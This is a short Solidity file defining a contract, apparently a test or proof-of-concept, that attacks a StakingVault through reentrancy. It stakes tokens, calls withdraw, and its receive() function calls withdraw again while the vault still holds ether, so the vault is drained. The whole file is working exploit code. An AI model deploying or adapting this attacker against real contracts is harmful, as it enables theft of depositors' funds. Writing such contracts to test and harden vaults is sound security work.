// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./StakingVault.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract MaliciousAttacker {
    StakingVault public vault;
    IERC20 public token;
    uint256 public amount;

    constructor(address _vault, address _token) {
        vault = StakingVault(payable(_vault));
        token = IERC20(_token);
    }

    function stake(uint256 _amount) external {
        token.approve(address(vault), _amount);
        vault.stake(_amount);
    }

    function attack(uint256 _amount) external {
        amount = _amount;
        vault.withdraw(_amount);
    }

    receive() external payable {
        if (address(vault).balance >= amount) {
            vault.withdraw(amount);
        }
    }
}
